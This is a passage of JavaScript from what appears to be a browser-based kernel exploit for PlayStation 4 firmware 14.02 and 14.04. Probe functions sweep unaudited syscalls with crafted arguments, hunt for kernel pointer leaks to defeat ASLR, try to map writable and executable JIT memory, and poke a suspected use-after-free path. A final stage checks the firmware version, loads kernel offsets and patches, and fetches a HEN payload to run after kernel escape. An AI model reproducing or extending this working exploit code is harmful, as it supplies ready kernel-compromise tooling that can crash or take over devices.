    let rv;
    try { rv = sc(num, buf.at, 0x40, 0, 0, 0).i32; }
    catch (e) { rv = "EX " + e.message; }
    syncSay("[storm3] S2 RV sys=" + num + " rv=" + rv + " e=" + host().errno());
    huntLine("S3 sys=" + num, buf, 0x600, rv, host().errno());
    const ch = storm3Changed(buf, 0x600);
    syncSay("[storm3] S2 DUMP sys=" + num + " changed=" + ch.length +
      (ch.length ? " [" + ch.join(" ") + "]" : ""));
  }

  /* --- S1: safe selectors, minus skip --- */
  syncSay("[storm3] S1 622 selector sweep (" + SELS_SAFE.length + ") minus skip");
  for (let i = 0; i < SELS_SAFE.length; i++) {
    const sel = SELS_SAFE[i];
    if (skip[sel]) { syncSay("[storm3] S1 SKIP sel=0x" + sel.toString(16)); continue; }
    const st = stubFor(622);
    if (!st) { syncSay("[storm3] S1 622 stub missing"); break; }
    const ctrl = alloc(0x80); wipe(ctrl, 0x80);
    for (let k = 0; k < 0x40; k += 8) ctrl.dv.setUint32(k, sel + k, true);
    const status = alloc(0x80); wipe(status, 0x80);
    syncSay("[storm3] S1 ENTER sel=0x" + sel.toString(16));
    let rv;
    try { rv = sc(622, sel, 0, status.at, ctrl.at, 0x40).i32; }
    catch (e) { rv = "EX " + e.message; }
    syncSay("[storm3] S1 RV sel=0x" + sel.toString(16) + " rv=" + rv + " e=" + host().errno());
    huntLine("S3 sel=0x" + sel.toString(16) + " status", status, 0x80, rv, host().errno());
    huntLine("S3 sel=0x" + sel.toString(16) + " ctrl", ctrl, 0x80, rv, host().errno());
  }

  /* --- LAST: suspected/known lethals, isolated --- */
  for (let i = 0; i < TAIL.length; i++) {
    const sel = TAIL[i];
    if (skip[sel]) { syncSay("[storm3] TAIL SKIP sel=0x" + sel.toString(16)); continue; }
    const ctrl = alloc(0x80); wipe(ctrl, 0x80);
    const status = alloc(0x80); wipe(status, 0x80);
    syncSay("[storm3] TAIL ENTER sel=0x" + sel.toString(16) + " (killer; all work logged)");
    let rv;
    try { rv = sc(622, sel, 0, status.at, ctrl.at, 0x40).i32; }
    catch (e) { rv = "EX " + e.message; }
    syncSay("[storm3] TAIL RV sel=0x" + sel.toString(16) + " rv=" + rv + " e=" + host().errno());
    huntLine("S3 tail=0x" + sel.toString(16) + " status", status, 0x80, rv, host().errno());
    huntLine("S3 tail=0x" + sel.toString(16) + " ctrl", ctrl, 0x80, rv, host().errno());
  }

  syncSay("[storm3] DONE");
  return { ok: true };
}

export function probeStorm(ctx) {
  STATE.ctx = ctx;
  syncSay("[storm] START high-risk crafted-arg kernel surface sweep (reordered)");
  seedStubs();

  /* 30 selectors known/suspected safe; 0x1 is isolated at the very end. */
  const SELS = [0, 2, 3, 4, 5, 0x10, 0x100, 0x102, 0x104, 0x106, 0x107,
    0x120, 0x121, 0x122, 0x123, 0x124, 0x125, 0x126, 0x127, 0x128, 0x129,
    0x12a, 0x12b, 0x12d, 0x12e, 0x12f, 0x130, 0x131, 0x132, 0x133];
  const UNAUDITED = [601, 568, 621, 629, 390, 652, 165, 533, 562, 482, 45,
    209, 488, 22, 679, 549, 538, 630, 31, 32, 602, 627, 487, 393, 534,
    423, 312, 311, 79, 392, 13, 36, 484, 98, 587, 637, 483, 141, 359];
  surfStubScan([622].concat(UNAUDITED));

  /* --- S2 FIRST: 39 unaudited syscalls with crafted args --- */
  syncSay("[storm] S2 unaudited syscall sweep (" + UNAUDITED.length + ") FIRST");
  for (let i = 0; i < UNAUDITED.length; i++) {
    const num = UNAUDITED[i];
    const st = stubFor(num);
    if (!st) { syncSay("[storm] S2 sys " + num + " stub missing"); continue; }
    const buf = alloc(0x200); wipe(buf, 0x200);
    for (let k = 0; k < 0x40; k += 8) buf.dv.setUint32(k, 0x40 + k, true);
    syncSay("[storm] S2 ENTER sys=" + num);
    let rv;
    try { rv = sc(num, buf.at, 0x40, 0, 0, 0).i32; }
    catch (e) { rv = "EX " + e.message; }
    syncSay("[storm] S2 RV sys=" + num + " rv=" + rv + " e=" + host().errno());
    huntLine("S2 sys=" + num, buf, 0x200, rv, host().errno());
  }

  /* --- S1: 30 safe selectors --- */
  syncSay("[storm] S1 622 selector sweep (" + SELS.length + ") safe set");
  for (let i = 0; i < SELS.length; i++) {
    const sel = SELS[i];
    const st = stubFor(622);
    if (!st) { syncSay("[storm] S1 622 stub missing"); break; }
    const ctrl = alloc(0x80); wipe(ctrl, 0x80);
    for (let k = 0; k < 0x40; k += 8) ctrl.dv.setUint32(k, sel + k, true);
    const status = alloc(0x80); wipe(status, 0x80);
    syncSay("[storm] S1 ENTER sel=0x" + sel.toString(16));
    let rv;
    try { rv = sc(622, sel, 0, status.at, ctrl.at, 0x40).i32; }
    catch (e) { rv = "EX " + e.message; }
    syncSay("[storm] S1 RV sel=0x" + sel.toString(16) + " rv=" + rv + " e=" + host().errno());
    huntLine("S1 sel=0x" + sel.toString(16) + " status", status, 0x80, rv, host().errno());
    huntLine("S1 sel=0x" + sel.toString(16) + " ctrl", ctrl, 0x80, rv, host().errno());
  }

  /* --- LAST: known lethal sel=0x1, isolated so nothing is lost --- */
  syncSay("[storm] S1-LAST ENTER sel=0x1 (known WebProcess killer; all other work already logged)");
  {
    const ctrl = alloc(0x80); wipe(ctrl, 0x80);
    const status = alloc(0x80); wipe(status, 0x80);
    let rv;
    try { rv = sc(622, 0x1, 0, status.at, ctrl.at, 0x40).i32; }
    catch (e) { rv = "EX " + e.message; }
    syncSay("[storm] S1-LAST RV sel=0x1 rv=" + rv + " e=" + host().errno());
    huntLine("S1-LAST sel=0x1 status", status, 0x80, rv, host().errno());
    huntLine("S1-LAST sel=0x1 ctrl", ctrl, 0x80, rv, host().errno());
  }

  syncSay("[storm] DONE");
  return { ok: true };
}

export function probeHunt2(ctx) {
  STATE.ctx = ctx;
  syncSay("[hunt2] START H6 discriminator + H4 fix");
  seedStubs();
  surfStubScan([97, 118, 202, 592, 593]);

  /* --- H4 fixed: info[0] = 0x160 --- */
  const handles = alloc(4 * 0x300); wipe(handles, 4 * 0x300);
  const cnt = alloc(8); cnt.dv.setUint32(0, 0, true);
  const dl = sc(S.dynlib_get_list, handles.at, 0x300, cnt.at).i32;
  const nH = Math.min(cnt.dv.getUint32(0, true) >>> 0, 0x300);
  syncSay("[hunt2] H4 dynlib_get_list rv=" + dl + " e=" + host().errno() + " count=" + nH);
  for (let i = 0; i < Math.min(nH, 16); i++) {
    const h = handles.dv.getInt32(i * 4, true);
    const info = alloc(0x160); wipe(info, 0x160);
    info.dv.setUint32(0, 0x160, true);
    const rv = sc(S.dynlib_get_info, h, info.at).i32;
    huntLine("H4 info(" + h + ")", info, 0x160, rv, host().errno());
    if (rv === 0) {
      let s = "";
      for (let o = 0x100; o + 8 <= 0x160; o += 8) {
        let lo = 0, hi = 0;
        for (let k = 0; k < 4; k++) lo |= info.u8[o + k] << (8 * k);
        for (let k = 0; k < 4; k++) hi |= info.u8[o + 4 + k] << (8 * k);
        s += huntHex(hi, lo) + " ";
      }
      syncSay("[hunt2] H4 info(" + h + ") qwords@0x100=[" + s.trim() + "]");
    }
  }

  /* --- H6 detail: dump actual qwords --- */
  const pr = host().p;
  function scan(base, tag, limit) {
    if (!base) { syncSay("[hunt2] " + tag + " no base"); return; }
    const vals = [], offs = [], hiCount = {};
    let aligned = 0;
    try {
      for (let o = 0; o < limit; o += 8) {
        const q = pr.read8(plus(base, o));
        const hi = q.hi >>> 0, lo = q.low >>> 0;
        if ((hi >>> 24) !== 0xff || ((hi >>> 16) & 0xff) < 0x80) continue;
        if (!lo && !(hi & 0xffff)) continue;
        vals.push(huntHex(hi, lo)); offs.push(o);
        const k = ("00000000" + hi.toString(16)).slice(-8);
        hiCount[k] = (hiCount[k] || 0) + 1;
        if ((lo & 7) === 0) aligned++;
      }
    } catch (ex) { syncSay("[hunt2] " + tag + " read-ex " + ex.message); }
    const distinctHi = Object.keys(hiCount).length;
    const topHi = Object.keys(hiCount)
      .sort(function (a, b) { return hiCount[b] - hiCount[a]; })
      .slice(0, 8).map(function (k) { return k + ":" + hiCount[k]; });
    syncSay("[hunt2] " + tag + " limit=0x" + limit.toString(16) +
      " hits=" + vals.length + " aligned=" + aligned + " distinctHi=" + distinctHi +
      " topHi=[" + topHi.join(" ") + "]");
    for (let i = 0; i < Math.min(vals.length, 48); i += 8) {
      syncSay("[hunt2] " + tag + " vals[" + i + ".." + Math.min(i + 8, vals.length) + "]=" +
        vals.slice(i, i + 8).map(function (v, j) { return "+" + offs[i + j].toString(16) + "=" + v; }).join(" "));
    }
  }
  scan(host().libkernelBase, "H6 libkernel", 0x10000);
  scan(host().webkitBase, "H6 webkit(control)", 0x10000);

  syncSay("[hunt2] DONE");
  return { ok: true };
}

export function probeHunt(ctx) {
  STATE.ctx = ctx;
  syncSay("[hunt] START read-only kernel-pointer leak hunt");
  seedStubs();
  const seeded = surfStubScan([97, 118, 202, 592, 593]);
  const need = [S.sysctl, S.socket, S.dynlib_get_list, S.dynlib_get_info];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) { syncSay("[hunt] BLOCKED no stub " + miss.join(",")); return { ok: false }; }

  const pid = sc(S.getpid).i32;
  syncSay("[hunt] pid=" + pid + " libkernel=0x" +
    (host().libkernelBase ? host().libkernelBase.toString(16) : "?"));

  const buf = alloc(0x10000);
  const lbuf = alloc(8);

  /* --- H0: which {0,sub} does NAME2OID / NEXT? --- */
  let nextSub = -1, n2oSub = -1;
  for (const sub of [2, 3, 4]) {
    const nm = cstr("kern.ostype");
    const ob = alloc(64); wipe(ob, 64);
    const ol = alloc(8); ol.dv.setUint32(0, 64, true);
    const m = huntMib([0, sub]);
    const rv = sc(S.sysctl, m.at, 2, ob.at, ol.at, nm.at, 11).i32;
    const used = Math.min(ol.dv.getUint32(0, true) >>> 0, 64);
    const oid = huntOidFrom(ob, Math.floor(used / 4));
    syncSay("[hunt] H0 {0," + sub + "} NAME2OID('kern.ostype') rv=" + rv +
      " oid=[" + oid.join(",") + "] e=" + host().errno());
    if (rv === 0 && oid.length === 2 && oid[0] === 1 && oid[1] === 1) n2oSub = sub;
  }
  /* NEXT: new = [1], old = next OID */
  for (const sub of [2, 3, 4]) {
    const inb = huntMib([1]);
    const ob = alloc(64); wipe(ob, 64);
    const ol = alloc(8); ol.dv.setUint32(0, 64, true);
    const m = huntMib([0, sub]);
    const rv = sc(S.sysctl, m.at, 2, ob.at, ol.at, inb.at, 4).i32;
    const used = Math.min(ol.dv.getUint32(0, true) >>> 0, 64);
    const oid = huntOidFrom(ob, Math.floor(used / 4));
    syncSay("[hunt] H0 {0," + sub + "} NEXT([1]) rv=" + rv +
      " oid=[" + oid.join(",") + "] e=" + host().errno());
    if (rv === 0 && oid.length >= 2 && oid[0] === 1 && oid.join(",") !== "1" && nextSub < 0) nextSub = sub;
  }
  syncSay("[hunt] H0 constants NAME2OID=" + n2oSub + " NEXT=" + nextSub);

  /* --- H1: bounded sysctl tree walk --- */
  if (nextSub < 0) syncSay("[hunt] H1 skipped (NEXT unresolved)");
  if (nextSub >= 0) {
    let oid = [1];
    for (let i = 0; i < 40; i++) {
      const inb = huntMib(oid);
      const ob = alloc(64); wipe(ob, 64);
      const ol = alloc(8); ol.dv.setUint32(0, 64, true);
      const m = huntMib([0, nextSub]);
      const rv = sc(S.sysctl, m.at, 2, ob.at, ol.at, inb.at, oid.length * 4).i32;
      if (rv !== 0) { syncSay("[hunt] H1 walk stop rv=" + rv + " e=" + host().errno()); break; }
      const used = Math.min(ol.dv.getUint32(0, true) >>> 0, 64);
      const nx = huntOidFrom(ob, Math.floor(used / 4));
      if (nx.length === 0 || nx.join(",") === oid.join(",")) break;
      oid = nx;
      wipe(buf, 0x10000);
      const r = huntSysctl(oid, buf, lbuf);
      huntLine("H1 oid=[" + oid.join(",") + "]", buf, r.used, r.rv, r.e);
    }
  }

  /* --- H2: numeric MIB sweep --- */
  for (let sub = 0; sub <= 24; sub++) {
    wipe(buf, 0x10000);
    const r = huntSysctl([1, 14, sub, pid], buf, lbuf);
    huntLine("H2 kern.proc." + sub + ".pid", buf, r.used, r.rv, r.e);
  }
  for (let x = 0; x <= 30; x++) {
    wipe(buf, 0x10000);
    const r = huntSysctl([1, x], buf, lbuf);
    huntLine("H2 kern." + x, buf, r.used, r.rv, r.e);
  }

  /* --- H3: named nodes --- */
  const names = [
    "kern.msgbuf", "kern.bootfile", "kern.dumpdev", "kern.ps_strings",
    "kern.usrstack", "kern.module_path", "kern.proc.all", "kern.file",
    "kern.ipc.maxpipekva", "kern.geom.confxml",
    "vm.kmem_map", "vm.kmem_map_free", "vm.vmtotal", "vm.zone",
    "hw.physmem", "hw.usermem", "hw.bus_devices",
    "net.inet.tcp.pcblist", "net.inet.udp.pcblist", "net.inet.raw.pcblist",
    "net.inet.divert.pcblist", "net.local.stream.pcblist",
    "net.local.dgram.pcblist", "net.inet.sctp.assoclist",
    "debug.kdb.available", "debug.ddb", "vfs.mounts",
  ];
  for (let i = 0; i < names.length; i++) {
    const nm = names[i];
    const c = cstr(nm);
    let oid = null;
    if (n2oSub >= 0) {
      const ob = alloc(64); wipe(ob, 64);
      const ol = alloc(8); ol.dv.setUint32(0, 64, true);
      const m = huntMib([0, n2oSub]);
      const rv = sc(S.sysctl, m.at, 2, ob.at, ol.at, c.at, nm.length).i32;
      const used = Math.min(ol.dv.getUint32(0, true) >>> 0, 64);
      const o = huntOidFrom(ob, Math.floor(used / 4));
      if (rv === 0 && o.length) oid = o;
    }
    if (!oid) { syncSay("[hunt] H3 " + nm + " name-unresolved"); continue; }
    wipe(buf, 0x10000);
    const r = huntSysctl(oid, buf, lbuf);
    huntLine("H3 " + nm, buf, r.used, r.rv, r.e);
  }

  /* --- H4: dynlib_get_list with a REAL buffer --- */
  const handles = alloc(0x400); wipe(handles, 0x400);
  const cnt = alloc(8); cnt.dv.setUint32(0, 0, true);
  syncSay("[hunt] H4 ENTER dynlib_get_list(buf,64,cnt)");
  const dl = sc(S.dynlib_get_list, handles.at, 64, cnt.at).i32;
  const nH = Math.min(cnt.dv.getUint32(0, true) >>> 0, 64);
  syncSay("[hunt] H4 RV dynlib_get_list rv=" + dl + " e=" + host().errno() + " count=" + nH);
  huntLine("H4 handles", handles, Math.min(nH * 4, 0x400), dl, host().errno());
  for (let i = 0; i < Math.min(nH, 8); i++) {
    const h = handles.dv.getInt32(i * 4, true);
    const info = alloc(0x200); wipe(info, 0x200);
    syncSay("[hunt] H4 ENTER dynlib_get_info(" + h + ")");
    const ir = sc(S.dynlib_get_info, h, info.at).i32;
    huntLine("H4 info(" + h + ")", info, 0x200, ir, host().errno());
  }

  /* --- H5: getsockopt (kernel -> user copyout) --- */
  const fd = sc(S.socket, 2, 1, 0).i32;
  syncSay("[hunt] H5 socket fd=" + fd + " e=" + host().errno());
  if (fd >= 0) {
    const levels = [0xffff, 0, 41, 6, 17];
    for (let li = 0; li < levels.length; li++) {
      for (let on = 0; on <= 12; on++) {
        const ob = alloc(0x400); wipe(ob, 0x400);
        const ol = alloc(8); ol.dv.setUint32(0, 0x400, true);
        const rv = sc(118, fd, levels[li], on, ob.at, ol.at).i32;
        const used = Math.min(ol.dv.getUint32(0, true) >>> 0, 0x400);
        if (rv !== 0) continue;
        huntLine("H5 getsockopt L" + levels[li] + " O" + on, ob, used, rv, host().errno());
      }
    }
    sc(S.close, fd);
  }

  /* --- H6: scan libkernel mapped image --- */
  const lk = host().libkernelBase;
  if (lk) {
    const pr = host().p;
    let found = 0, strong = 0, first = "none";
    try {
      for (let o = 0; o < 0x10000; o += 8) {
        const q = pr.read8(plus(lk, o));
        const hi = q.hi >>> 0;
        if ((hi >>> 24) !== 0xff || ((hi >>> 16) & 0xff) < 0x80) continue;
        const lo = q.low >>> 0;
        if (!lo && !(hi & 0xffff)) continue;
        found++;
        if (((hi >>> 8) & 0xff) === 0xff) strong++;
        if (first === "none") {
          first = "0x" + ("00000000" + hi.toString(16)).slice(-8) +
                  ("00000000" + lo.toString(16)).slice(-8) + "@+0x" + o.toString(16);
        }
      }
    } catch (ex) { syncSay("[hunt] H6 read-ex " + ex.message); }
    syncSay("[hunt] H6 libkernel scan 0..0x10000 hits=" + found + " strong=" + strong + " first=" + first);
  }

  syncSay("[hunt] DONE");
  return { ok: true, n2o: n2oSub, next: nextSub };
}

export function probeLeak(ctx) {
  STATE.ctx = ctx;
  syncSay("[leak] START -- 5 read-only probes, no kernel writes");
  seedStubs();
  const c = host();
  syncSay("[leak] L1 bases libkernel=0x" + (c.libkernelBase ? c.libkernelBase.toString(16) : "?") +
    " webkit=0x" + (c.webkitBase ? c.webkitBase.toString(16) : "?"));
  const pid = stubFor(S.getpid) ? sc(S.getpid).i32 : -1;
  syncSay("[leak] L1 pid=" + pid);
  sysctlProbe("L2 kern.ostype", [1, 1]);
  sysctlProbe("L3 kern.proc.all", [1, 14, 0]);
  sysctlProbe("L4 kern.proc.pid", [1, 14, 1, pid]);
  sysctlProbe("L5 kern.file", [1, 15]);
  syncSay("[leak] DONE (a kernel pointer here is an ASLR input, not kernel R/W)");
  return { ok: true };
}

export function probeSurf(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, kcore: [], stubs: {}, results: [], reasons: [] };
  syncSay("[surf] START -- panic-prone reachability, least->most dangerous, sync-flushed");

  seedStubs();
  const need = [S.open, S.read, S.close, S.mmap];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) {
    out.reasons.push("no libkernel stub for " + miss.join(","));
    syncSay("[surf] BLOCKED " + out.reasons[0]);
    return out;
  }

  const nums = [547, 533, 653, 629, 622];
  const found = surfStubScan(nums);
  out.stubs = {
    found: Object.keys(found).map(Number),
    missing: nums.filter(function (n) { return !found[n]; }),
  };
  syncSay("[surf] stub-scan: " + nums.map(function (n) {
    return n + "=" + (found[n] ? "found" : "missing");
  }).join(" "));
  const ss = STATE.surfScan || {};
  syncSay("[surf] scan-window limit=0x" + (ss.limit || 0).toString(16)
    + " candidates=" + (ss.candidates || 0)
    + " max-syscall-seen=" + (ss.maxn || 0)
    + " high=[" + (ss.high || []).join(",") + "]");

  /* 1) read-only /proc kernel-memory candidates -- cheapest, no syscall switch */
  const paths = ["/proc/kcore", "/proc/0/mem", "/proc/1/mem", "/proc/self/mem", "/proc/curproc/mem"];
  const rb = alloc(64);
  for (let i = 0; i < paths.length; i++) {
    const p = paths[i];
    syncSay("[surf] ENTER open/read " + p);
    const fd = sc(S.open, cstr(p).at, 0).i32;
    if (fd < 0) {
      const e = host().errno();
      out.kcore.push({ path: p, open: false, errno: e });
      syncSay("[surf] RV " + p + " open=NO e=" + e);
      continue;
    }
    wipe(rb, 64);
    const rv = sc(S.read, fd, rb.at, 64).i32;
    const e = host().errno();
    let hx = "";
    for (let k = 0; k < 16 && k < rv; k++) hx += (rb.u8[k] < 16 ? "0" : "") + rb.u8[k].toString(16);
    out.kcore.push({ path: p, open: true, fd: fd, read: rv, bytes: hx });
    syncSay("[surf] RV " + p + " open=YES fd=" + fd + " read=" + rv + " e=" + e + " bytes=[" + hx + "]");
    sc(S.close, fd);
  }

  /* 2) query_memory_protection(547) -- read-only query */
  if (found[547]) {
    syncSay("[surf] ENTER 547 query_memory_protection");
    const r = host().callAddr(found[547], [0, 0, 0, 0]).i32;
    syncSay("[surf] RV 547 rv=" + r + " e=" + host().errno());
    out.results.push({ n: 547, rv: r });
  }

  /* 3) jitshm_create(533) -- if this opens, the RWX path needs no UAF */
  if (found[533]) {
    syncSay("[surf] ENTER 533 jitshm_create name=jit0 size=0x10000");
    const nm = cstr("jit0");
    let f = host().callAddr(found[533], [nm.at, 0x10000, 0]).i32;
    syncSay("[surf] RV 533 jit0 fd=" + f + " e=" + host().errno());
    if (f < 0) {
      syncSay("[surf] ENTER 533 jitshm_create name=NULL");
      f = host().callAddr(found[533], [0, 0x10000, 0]).i32;
      syncSay("[surf] RV 533 null fd=" + f + " e=" + host().errno());
    }
    if (f >= 0) {
      syncSay("[surf] ENTER mmap PROT_RWX jitshm fd=" + f);
      const m = sc(S.mmap, 0, 0x10000, 7, 1, f, 0);
      const va = m.lo >>> 0;
      syncSay("[surf] RV mmap va=0x" + va.toString(16) + " hi=0x" + (m.hi >>> 0).toString(16) + " e=" + host().errno());
      if (va !== 0xffffffff) syncSay("[surf] *** RWX JIT PAGE MAPPED va=0x" + va.toString(16));
      sc(S.close, f);
    }
    out.results.push({ n: 533, fd: f });
  }

  /* 4) blockpool_open(653) -- Sony DMEM pool, never swept */
  if (found[653]) {
    syncSay("[surf] ENTER 653 blockpool_open");
    const r = host().callAddr(found[653], [0, 0, 0]).i32;
    syncSay("[surf] RV 653 rv=" + r + " e=" + host().errno());
    if (r >= 0) sc(S.close, r);
    out.results.push({ n: 653, rv: r });
  }

  /* 5) physhm_open(629) -- types 0..2, then 0xb (the 'wrong memory type' panic) */
  if (found[629]) {
    const types = [0, 1, 2, 0xb];
    for (let i = 0; i < types.length; i++) {
      const t = types[i];
      const pa = alloc(32);
      wipe(pa, 32);
      pa.dv.setUint32(0, t, true);
      syncSay("[surf] ENTER 629 physhm_open type=0x" + t.toString(16));
      const r = host().callAddr(found[629], [pa.at, 0x10000, 0]).i32;
      const e = host().errno();
      syncSay("[surf] RV 629 type=0x" + t.toString(16) + " rv=" + r + " e=" + e);
      if (r >= 0) { sc(S.close, r); break; }
      if (e !== 22 && e !== 1 && e !== 0) break;
    }
    out.results.push({ n: 629 });
  }

  /* 6) ipmimgr_call(622) -- 44 panic sites, op=arg0 switch. LAST. */
  if (found[622]) {
    for (let op = 0; op <= 3; op++) {
      syncSay("[surf] ENTER 622 ipmimgr_call op=" + op + " (panic sites)");
      const r = host().callAddr(found[622], [op, 0, 0, 0, 0]).i32;
      syncSay("[surf] RV 622 op=" + op + " rv=" + r + " e=" + host().errno());
      out.results.push({ n: 622, op: op, rv: r });
    }
  }

  out.ok = out.reasons.length === 0;
  syncSay("[surf] DONE -- survived every probe (no panic this run)");
  return out;
}

/* ---------------------------------------------------------------- ipm probe
 *
 * Single call: 622 ipmimgr_call with op=1 only, the walker path that the
 * I070-I077 UAF candidate sits on. Logs ENTER synchronously before the call.
 * A panic or page death leaves that ENTER as the last line. No other syscall.
 * ------------------------------------------------------------------------ */

export function probeIpm(ctx) {
  STATE.ctx = ctx;
  syncSay("[ipm] START -- single call 622 op=1 (UAF candidate path)");
  seedStubs();
  const found = surfStubScan([622]);
  syncSay("[ipm] stub 622=" + (found[622] ? "found" : "missing"));
  if (!found[622]) return { ok: false };
  syncSay("[ipm] ENTER 622 ipmimgr_call op=1");
  const r = host().callAddr(found[622], [1, 0, 0, 0, 0]).i32;
  syncSay("[ipm] RV 622 op=1 rv=" + r + " e=" + host().errno());
  syncSay("[ipm] DONE");
  return { ok: true, rv: r };
}

/* ---------------------------------------------------------------- errno probe
 *
 * Checks whether host().errno() is trustworthy. Calls syscalls whose errno
 * is known in advance (close(-1)=EBADF 9, read(-1)=EBADF 9, open(missing)=
 * ENOENT 2) and a success call (getpid), then re-reads errno to see whether
 * success leaves it stale. Benign: no writes, no kernel objects touched.
 * ------------------------------------------------------------------------ */

export function probeErrno(ctx) {
  STATE.ctx = ctx;
  syncSay("[errno] START -- known-answer errno check");
  seedStubs();
  const cases = [
    { name: "close(-1)", want: 9, run: function () { return sc(S.close, -1).i32; } },
    { name: "read(-1)", want: 9, run: function () { const b = alloc(8); return sc(S.read, -1, b.at, 8).i32; } },
    { name: "open(missing)", want: 2, run: function () { return sc(S.open, cstr("/nonexistent_afterglow").at, 0).i32; } },
    { name: "getpid(ok)", want: null, run: function () { return sc(S.getpid).i32; } },
  ];
  let pass = 0, fail = 0;
  for (let i = 0; i < cases.length; i++) {
    const c = cases[i];
    syncSay("[errno] ENTER " + c.name);
    const rv = c.run();
    const e = host().errno();
    const e2 = host().errno();
    const stable = e === e2;
    let verdict;
    if (c.want === null) verdict = "info";
    else if (rv === -1 && e === c.want) { verdict = "MATCH"; pass++; }
    else { verdict = "MISMATCH"; fail++; }
    syncSay("[errno] RV " + c.name + " rv=" + rv + " errno=" + e + " reread=" + e2
      + " stable=" + stable + " want=" + (c.want === null ? "-" : c.want) + " -> " + verdict);
  }
  const stale = host().errno();
  syncSay("[errno] SUMMARY match=" + pass + " mismatch=" + fail + " errno-after-getpid=" + stale);
  syncSay("[errno] DONE");
  return { pass: pass, fail: fail };
}

/* ---------------------------------------------------------------- bp probe
 *
 * Blockpool follow-up. On 14.04 syscall 653 returned a live fd while every
 * other DMEM-adjacent surface was refused. Read-only probes only: read,
 * lseek, FIONBIO ioctl, mmap PROT_READ. Nothing is written to the fd and
 * nothing is written to the kernel. mmap is the one uncertain step.
 * ------------------------------------------------------------------------ */

export function probeBlockpool(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, fd: -1, read: null };
  syncSay("[bp] START blockpool fd follow-up (read-only)");
  seedStubs();
  const need = [S.open, S.read, S.close, S.mmap, S.lseek, S.ioctl];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) { syncSay("[bp] BLOCKED no libkernel stub for " + miss.join(",")); return out; }

  const found = surfStubScan([653]);
  syncSay("[bp] stub 653=" + (found[653] ? "found" : "missing"));
  if (!found[653]) return out;

  syncSay("[bp] ENTER 653 blockpool_open(0,0,0)");
  const fd = host().callAddr(found[653], [0, 0, 0]).i32;
  syncSay("[bp] RV 653 fd=" + fd + " e=" + host().errno());
  if (fd < 0) return out;
  out.fd = fd;

  const buf = alloc(64);
  wipe(buf, 64);
  syncSay("[bp] ENTER read(fd=" + fd + ",64)");
  const rv = sc(S.read, fd, buf.at, 64).i32;
  syncSay("[bp] RV read=" + rv + " e=" + host().errno() + " bytes=[" + hexPreview(buf.u8, 32) + "]");
  out.read = rv;

  const cur = sc(S.lseek, fd, 0, 1).i32;
  syncSay("[bp] RV lseek(cur)=" + cur + " e=" + host().errno());

  const one = alloc(4);
  one.dv.setUint32(0, 1, true);
  syncSay("[bp] ENTER ioctl FIONBIO");
  const ir = sc(S.ioctl, fd, 0x8004667e, one.at).i32;
  syncSay("[bp] RV ioctl=" + ir + " e=" + host().errno());

  syncSay("[bp] ENTER mmap(fd=" + fd + ",0x4000,PROT_READ,MAP_SHARED,0)");
  const m = sc(S.mmap, 0, 0x4000, 1, 1, fd, 0);
  const va = m.lo >>> 0;
  syncSay("[bp] RV mmap va=0x" + va.toString(16) + " hi=0x" + (m.hi >>> 0).toString(16) + " e=" + host().errno());
  if (va !== 0xffffffff) {
    let hx = "";
    const base = v(m.lo, m.hi);
    for (let k = 0; k < 8; k++) {
      const q = host().p.read8(plus(base, k * 8));
      hx += ("00000000" + q.low.toString(16)).slice(-8) + ("00000000" + q.hi.toString(16)).slice(-8);
    }
    syncSay("[bp] MAP dump=[" + hx + "]");
  }

  sc(S.close, fd);
  syncSay("[bp] closed fd=" + fd);
  out.ok = true;
  syncSay("[bp] DONE");
  return out;
}

async function attempt(ctx, opts) {
  STATE.ctx = ctx;
  opts = opts || {};
  STATE.retry = false;
  // The 14.04 "surface" probes below call panic-prone syscalls (physhm type=0xb,
  // ipmimgr, blockpool variants). They are research-only and MUST NOT run in the
  // real kernel stage -- they fire before the UAF and hard-crash the WebProcess.
  // Probe mode uses probeAfterglow(), so this stays off unless explicitly asked.
  const RESEARCH = !!(opts && opts.research);
  const ua = navigator.userAgent || "";
  say("[ua] " + ua.slice(0, 120));
  const is1402raw = /PlayStation\s+4[\/ ]14\.02(?![0-9])/i.test(ua);
  const is1404raw = /PlayStation\s+4[\/ ]14\.04(?![0-9])/i.test(ua);
  // #fw1404 in URL hash forces 14.04 K offsets regardless of UA
  const forceFw1404 = (typeof location !== "undefined" && location.hash && location.hash.indexOf("fw1404") !== -1);
  const is1404 = is1404raw || forceFw1404;
  const is1402 = is1402raw && !forceFw1404;
  _is1404 = is1404; // expose to module-scope helpers (loadPayload size guard)
  if (is1404) {
    say("KERNEL STAGE v4: FW 14.04 - K offsets + PATCHES + BOOTSTRAP loaded, swap_rbp=0x0a81418" + (forceFw1404 ? " [HASH-OVERRIDE]" : ""));
    Object.assign(K, K_1404);
    BOOTSTRAP = BOOTSTRAP_1404;
  } else if (is1402) {
    say("KERNEL STAGE v3: FW 14.02; clean-kernel 15-site byte guard");
  } else {
    say("[preflight] Unsupported user agent; refusing to run exploit");
    return false;
  }
  // run20: pre-fetch HEN before kernel ops on both paths.
  // 14.04: hen1404.bin (293532b) fetched before pinCore/seedStubs -- at this point
  //   only ~66MB is pinned (sprays=48), well under the OOM threshold.
  // 14.02: hen1402_184.bin as before. vorab passed to loadPayload -- no second fetch
  //   needed after escape, eliminating the post-uid-0 network round-trip.
  let preflightHen = null;
  if (!is1404) {
    const henBin14 = "hen1402_184.bin";
    preflightHen = await fetchBytes(henBin14, "preflight");
    if (!preflightHen || !preflightHen.length) {
      say("[preflight] HEN bin missing (tried " + henBin14 + "); no kernel operations performed");
      return false;
    }
    if (preflightHen.length !== 764096) {
      say("[preflight] hen1402_184.bin wrong size " + preflightHen.length + " (expected 764096); no kernel operations performed");
      return false;
    }
    if (preflightHen[0] !== 0xE9) {
      say("[preflight] HEN bin does not start with jmp (0xE9); not a raw payload, refusing");
      return false;
    }
    say("[preflight] HEN bin OK (" + preflightHen.length + " bytes, " + henBin14 + ")");
  } else {
    say("[21-pre] 14.04: pre-fetching hen1404.bin (sync XHR -- no GC pause)");
    preflightHen = fetchBytesSync("hen1404.bin");
    if (!preflightHen || !preflightHen.length) {
      say("[21-pre] hen1404.bin missing or empty -- kernel escape only");
      preflightHen = null;
    } else if (preflightHen[0] !== 0xe9) {
